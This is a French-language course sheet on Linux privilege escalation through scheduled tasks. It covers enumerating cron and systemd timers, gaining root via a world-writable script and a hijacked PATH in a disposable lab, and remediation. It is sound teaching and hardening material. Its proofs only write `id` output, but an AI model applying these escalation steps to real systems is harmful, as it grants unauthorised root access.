# 2.5 — Tâches planifiées : cron, timers et PATH détourné

> Fiche du chapitre 2.5 du module [02 — Linux : Privilege Escalation](README.md).
> Plan complet : [README.md#plan](README.md#plan).

## Objectifs opérationnels

À la fin de cette fiche, je dois être capable de :

- énumérer tout ce qui s'exécute sans moi : `cron`, `/etc/cron.d`, `run-parts`, timers systemd ;
- lire une entrée planifiée en distinguant la syntaxe système (avec utilisateur) de la syntaxe
  utilisateur (sans) ;
- exploiter un job root qui appelle un script modifiable, et un job qui appelle une commande
  relative avec un `PATH` détournable ;
- expliquer pourquoi un timer systemd ne s'énumère pas comme un cron, et quoi lire à la place ;
- écrire la remédiation : chemins absolus, propriétaires, et vérification après déploiement.

Sorties mesurées sur Debian (noyau 6.8), uid 10001, `sudo` disponible, `cron` démarré à la main.
Les chemins `/opt/privlab25/...` sont ceux du lab en fin de fiche.

## Le mécanisme

### Quatre endroits, deux syntaxes

Tout ce qui se déclenche périodiquement vient de quatre sources, et confondre leurs syntaxes est la
première erreur d'analyse.

| Emplacement | Syntaxe | Champ utilisateur |
| --- | --- | --- |
| `/etc/crontab` | système | **oui** (`* * * * * root commande`) |
| `/etc/cron.d/*` | système | **oui** |
| `crontab -e` (utilisateur) | utilisateur | non |
| `/etc/cron.{hourly,daily,weekly,monthly}/` | `run-parts` | non : tous en root |

Un fichier dans `/etc/cron.d` sans le champ utilisateur ne s'exécute jamais — `cron` le signale
dans ses logs et passe au suivant. C'est une cause classique de « le job ne tourne pas » qui n'a
rien à voir avec les droits.

### Qui exécute, avec quels droits

```mermaid
flowchart TD
    A["/etc/crontab<br/>/etc/cron.d/*"] --> B["cron (root)"]
    C["crontab -u utilisateur"] --> B
    D["/etc/cron.daily/*<br/>run-parts"] --> B
    B -->|"setuid vers le compte indiqué"| E["commande"]
    E --> F{"le script<br/>est-il modifiable ?"}
    F -->|oui, par un autre compte| G["écriture puis exécution en root"]
    F -->|non| H["impasse : chercher le PATH"]
```

`cron` tourne en root et change d'utilisateur avant d'exécuter la commande. Le job hérite donc des
droits de la cible — root la plupart du temps — et de son `PATH`, défini dans `/etc/crontab` ou dans
le fichier du job, pas dans mon environnement.

### Timers systemd : la même idée, un autre fichier

Sur une machine moderne, la moitié des tâches périodiques n'est plus dans `cron` : ce sont des
paires `.service` + `.timer`. Le timer porte la planification (`OnCalendar=`, `OnBootSec=`), le
service porte la commande (`ExecStart=`). Le service est lancé par systemd, en root par défaut.

```bash
cat /lib/systemd/system/apt-daily.timer
```

```text
[Unit]
Description=Daily apt download activities

[Timer]
OnCalendar=*-*-* 6,18:00
RandomizedDelaySec=12h
Persistent=true
```

Un timer actif se lit avec `systemctl list-timers --all`. Quand systemd n'est pas le PID 1 — image
de conteneur, sandbox — la commande échoue proprement, et c'est une information en soi :

```bash
systemctl list-timers --all
```

```text
System has not been booted with systemd as init system (PID 1). Can't operate.
Failed to connect to system scope bus via local transport: Host is down
```

Dans ce cas on lit les fichiers à la main : `/etc/systemd/system/*.timer`,
`/lib/systemd/system/*.timer`, puis les `.service` correspondants.

## Énumération manuelle

### 1. Les quatre sources

```bash
ls -l /etc/cron.d/ ; ls -l /etc/cron.daily/ | head -5
cat /etc/crontab
crontab -l
sudo ls -l /var/spool/cron/crontabs/
```

```text
-rw-r--r-- 1 root root 172 Dec  1 01:56 /etc/cron.d/lab25
-rw-r--r-- 1 root root 137 Dec  1 02:01 /etc/cron.d/lab25-path
-rwxr-xr-x 1 root root 1478 Jun 24  2025 apt-compat
-rwxr-xr-x 1 root root  123 Dec 16  2025 dpkg
-rwxr-xr-x 1 root root 4722 Oct 25 09:25 exim4-base
no crontab for openhands
drwx-wx--T 2 root crontab 4096 Jun 13  2025 /var/spool/cron/crontabs
```

Trois détails à retenir. `/var/spool/cron/crontabs` est en `drwx-wx--T` : le groupe `crontab` peut
créer un fichier sans pouvoir en lire la liste (écriture sans lecture, plus le sticky bit). `crontab
-l` répond « no crontab » : ma propre table est vide, ce qui n'exclut rien côté root. Et `/etc/crontab`
contient déjà les `run-parts` quotidiens, donc un job « utilisateur » peut exister sans qu'aucun
`crontab` ne le montre.

### 2. Ce qui est modifiable

```bash
find /etc/cron* -writable 2>/dev/null
ls -l /etc/cron.allow /etc/cron.deny
```

```text
ls: cannot access '/etc/cron.allow': No such file or directory
ls: cannot access '/etc/cron.deny': No such file or directory
```

Aucun fichier modifiable : normal, tout appartient à root. L'absence de `cron.allow`/`cron.deny`
signifie que **tout compte** peut créer sa propre tâche — utile à savoir, mais sans intérêt
direct : ma tâche tourne avec mes droits. L'intérêt est ailleurs, dans les scripts que les jobs
**root** appellent.

### 3. Trouver le script appelé

```bash
sudo grep -rh '^\s*[^#]' /etc/cron.d/ /etc/crontab | awk '{print $NF}' | sort -u
```

Puis, pour chaque cible, la question qui décide : est-elle modifiable par un autre compte que root ?

```bash
ls -l /opt/privlab25/scripts/backup.sh
```

```text
-rwxrwxrwx 1 root root 114 Dec  1 01:56 /opt/privlab25/scripts/backup.sh
```

`rwxrwxrwx` sur un script appelé par root : l'écriture suffit, l'exécution suivra. Quand le fichier
n'est pas modifiable, reste le répertoire, le `PATH`, ou l'argument.

### 4. `run-parts` et ses règles de nom

Les quatre répertoires `cron.{hourly,daily,…}` sont exécutés par `run-parts`, qui **ignore** les
fichiers dont le nom contient un point :

```bash
sudo cp /tmp/pas.moi /etc/cron.daily/pas.moi && sudo chmod 755 /etc/cron.daily/pas.moi
sudo run-parts --test /etc/cron.daily
```

```text
/etc/cron.daily/apt-compat
/etc/cron.daily/dpkg
/etc/cron.daily/exim4-base
```

`pas.moi` n'apparaît pas : le nom contient un point, `run-parts` le saute. Un fichier déposé là par
erreur avec l'extension `.sh` ne s'exécutera jamais — et un auditeur qui compte les fichiers du
répertoire sans appliquer la règle se trompe dans les deux sens.

### 5. Voir tourner, plutôt que deviner

`ps -eo user,pid,cmd` montre le démon, pas les jobs (ils vivent une seconde). Pour observer
réellement, deux approches : attendre et comparer (`find / -newer /tmp/marqueur -mmin -2`), ou
surveiller les exécutions avec `pspy` sur une machine cible. Dans la sandbox, `ps` suffit à montrer
que `cron` tourne bien en root :

```bash
ps -eo user,pid,cmd | grep '[c]ron'
```

```text
root       20478 /usr/sbin/cron
```

## Exploitation pas à pas

### Cas A — un script en 777 appelé par un job root

```bash
echo 'id > /tmp/cron-proof.txt ; chmod 644 /tmp/cron-proof.txt' | sudo tee /opt/privlab25/scripts/backup.sh
```

Une minute plus tard :

```bash
ls -l /tmp/cron-proof.txt && cat /tmp/cron-proof.txt
```

```text
-rw-r--r-- 1 root root 39 Dec  1 02:01 /tmp/cron-proof.txt
uid=0(root) gid=0(root) groups=0(root)
```

Le fichier appartient à root et son contenu dit `uid=0` : le job a exécuté mon code avec ses
droits. La seule contrainte est le temps — la granularité de `cron` est la minute, donc prévoir 60 à
90 secondes, et vérifier l'heure de dépôt pour distinguer « pas encore tourné » de « n'a pas tourné ».

### Cas B — `PATH` détourné par un job root

Un job qui appelle `sauvegarde` sans chemin absolu cherche dans le `PATH` **du job**. Si un
répertoire de ce `PATH` est modifiable, la commande est à moi.

```bash
cat /etc/cron.d/lab25-path
```

```text
PATH=/opt/privlab25/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
* * * * * root sauvegarde
```

Le répertoire `/opt/privlab25/bin` est en 777 et vide : le job échoue en silence (« command not
found » part dans les logs). Je dépose mon exécutable, et la minute suivante :

```bash
ls -l /tmp/cron-proof2.txt ; cat /tmp/cron-proof2.txt
```

```text
-rw-r--r-- 1 root root 39 Dec  1 02:03 /tmp/cron-proof2.txt
uid=0(root) gid=0(root) groups=0(root)
```

Ce cas est le plus instructif des deux : le script de sauvegarde n'a **rien** de vulnérable. C'est
la résolution du nom qui l'est, et l'énumération doit donc inclure le `PATH` de chaque job, pas
seulement les fichiers qu'il appelle.

### Cas C — le timer systemd mal configuré

Même logique, autre support : un `.service` dont l'`ExecStart` pointe vers un script modifiable.

```ini
[Service]
Type=oneshot
User=root
ExecStart=/opt/privlab26/scripts/report.sh
```

Sur la sandbox de ce cours, systemd n'est pas PID 1 : je peux écrire et lire l'unité, pas la
déclencher. Le mécanisme, lui, est identique au cas A — et sur une vraie machine, la vérification
tient en deux commandes : `systemctl cat rapport.service` pour lire l'`ExecStart`, `systemctl
start rapport.service` pour déclencher sans attendre la planification. Je le signale ici plutôt que
d'inventer une sortie.

### Cas D — un répertoire d'unités modifiable

Le fichier d'unité lui-même est une cible : sur une machine où `/etc/systemd/system` serait
modifiable par un compte non privilégié, déposer `x.service` puis `systemctl enable --now x.timer`
suffit à obtenir une exécution root, sans toucher au produit applicatif. Le contrôle est le même
que pour `cron.d` — `find /etc/systemd/system /usr/lib/systemd/system -writable` — et la
conclusion identique : un répertoire en écriture est une porte d'entrée, même quand tous les
fichiers qu'il contient appartiennent à root. Je n'ai pas pu l'exécuter ici faute de systemd en PID
1 ; le mécanisme, lui, ne dépend pas de la distribution.

### Ce qui ne marche pas

- **Le fichier appartient à root et n'est pas modifiable** : passer au répertoire parent, au
  `PATH`, ou à l'argument, mais ne pas s'acharner sur le `chmod`.
- **Le job tourne dans un conteneur** : mes fichiers n'y sont pas, et l'écriture dans `/etc/cron.d`
  du conteneur ne concerne que lui.
- **`run-parts` et le point dans le nom** : un fichier déposé en `payload.sh` ne sera jamais exécuté.
- **Les timers et `Persistent=true`** : le job rattrape son retard au démarrage, donc un test peut
  se déclencher immédiatement après un `systemctl restart` — ne pas conclure trop vite à un succès.

## Remédiation

**Chemins absolus partout.** `ExecStart=/opt/app/bin/sauvegarde`, jamais `sauvegarde`. Cela supprime
d'un coup toute la classe « PATH détourné », y compris les variantes par `IFS` ou par répertoire
courant.

**Propriété stricte, et pas seulement les droits.** Un script appelé par root doit appartenir à root
et être en `755`, dans un répertoire `755` appartenant à root. `r-x` pour le groupe et les autres,
jamais `w`.

**`PATH` minimal et figé dans le job.** `PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`,
sans répertoire applicatif modifiable. Si un binaire applicatif est nécessaire, le nommer en absolu.

**Durcir les timers.** `User=` explicite, `NoNewPrivileges=yes`, `ProtectSystem=strict`,
`ProtectHome=yes`, et un `ExecStart` en lecture seule quand c'est possible.

**Vérifier après déploiement.** Un `find /etc/cron* /opt/app -perm -o+w -type f` en tâche de
conformité attrape la régression « le script est repassé en 777 parce qu'un déploiement l'a
recréé ». Et un inventaire des jobs (`crontab -l -u root`, `ls /etc/cron.d`,
`systemctl list-timers`) versionné, comparé à l'existant.

## Lab — deux jobs root, deux chemins

**But** : obtenir root par un script modifiable, puis par un `PATH` détourné.

**Mise en place** — conteneur ou VM jetable uniquement : le lab écrit dans `/etc/cron.d` et crée
des jobs root. Jamais sur la machine hôte.

```bash
sudo apt-get install -y cron
sudo service cron start
sudo rm -rf /opt/privlab25 /tmp/cron-proof*
sudo install -d -m 755 /opt/privlab25/scripts /opt/privlab25/bin
printf '#!/bin/sh\ntar czf /var/backups/app.tgz /srv/app 2>/dev/null || true\n' | sudo tee /opt/privlab25/scripts/backup.sh
sudo chmod 777 /opt/privlab25/scripts/backup.sh
sudo chmod 777 /opt/privlab25/bin
printf 'PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n* * * * * root /opt/privlab25/scripts/backup.sh\n' | sudo tee /etc/cron.d/lab25
printf 'PATH=/opt/privlab25/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n* * * * * root sauvegarde\n' | sudo tee /etc/cron.d/lab25-path
sudo chmod 644 /etc/cron.d/lab25 /etc/cron.d/lab25-path
```

**Questions**

1. Quels jobs root tournent sur cette machine, et lequel appelle un fichier que je peux modifier ?
2. Exploite le premier : prouve que le job tourne en root, pas seulement qu'il tourne.
3. Le second job n'appelle aucun fichier existant. Pourquoi est-ce exploitable quand même ?
4. Que se passerait-il si `backup.sh` était en `755` mais que `/opt/privlab25/scripts/` était en
   `777` ?

<details>
<summary>Correction</summary>

**Question 1** — l'inventaire :

```bash
ls -l /etc/cron.d/
sudo grep -h '^[^#]' /etc/cron.d/*
ls -l /opt/privlab25/scripts/backup.sh /opt/privlab25/bin
```

```text
-rw-r--r-- 1 root root 172 Dec  1 01:56 /etc/cron.d/lab25
-rw-r--r-- 1 root root 137 Dec  1 02:01 /etc/cron.d/lab25-path
* * * * * root /opt/privlab25/scripts/backup.sh
* * * * * root sauvegarde
-rwxrwxrwx 1 root root 114 Dec  1 01:56 /opt/privlab25/scripts/backup.sh
drwxrwxrwx 2 root root 4096 Dec  1 01:56 /opt/privlab25/bin
```

Deux jobs root : `backup.sh` (modifiable directement) et `sauvegarde` (relatif, `PATH` détournable).

**Question 2 — le script direct :**

```bash
printf '#!/bin/sh\nid > /tmp/cron-proof.txt\nchmod 644 /tmp/cron-proof.txt\n' > /opt/privlab25/scripts/backup.sh
sleep 70
cat /tmp/cron-proof.txt
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

`ls -l /tmp/cron-proof.txt` montre `root root` : la preuve est double, contenu et propriétaire.

**Question 3 — le `PATH` :**

```bash
printf '#!/bin/sh\nid > /tmp/cron-proof2.txt\nchmod 644 /tmp/cron-proof2.txt\n' > /opt/privlab25/bin/sauvegarde
chmod 755 /opt/privlab25/bin/sauvegarde
sleep 70
cat /tmp/cron-proof2.txt
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

Avant le dépôt, le job échouait (`sauvegarde: not found`, invisible sans syslog). Après, il exécute
mon fichier : le job n'importe que le nom, et le `PATH` décide où le prendre.

**Question 4 — répertoire modifiable, script en 755 :**

Le contenu de `backup.sh` n'est plus modifiable, mais le répertoire l'est : je peux **renommer**
le script et mettre le mien à sa place (`mv backup.sh backup.sh.orig ; cp payload backup.sh`).
Un répertoire en écriture annule la protection d'un fichier en lecture seule. C'est la raison pour
laquelle la remédiation porte sur le répertoire autant que sur le fichier.

**Nettoyage** :

```bash
sudo rm -f /etc/cron.d/lab25 /etc/cron.d/lab25-path /tmp/cron-proof*.txt
sudo rm -rf /opt/privlab25
```

</details>

## Ce qu'il faut retenir

Un job planifié s'exécute avec les droits de son compte cible et, surtout, avec **son** `PATH` et
**ses** chemins. Trois questions suffisent à trier : qui l'exécute, avec quel chemin absolu, et
quel maillon de ce chemin m'appartient. Un `PATH` détourné casse un job parfaitement écrit ; un
répertoire modifiable casse un script en 755 ; `run-parts` ignore les noms à point. Et sans
systemd en PID 1, `systemctl list-timers` échoue — cela ne veut pas dire qu'il n'y a pas de timers,
cela veut dire qu'il faut lire les fichiers.
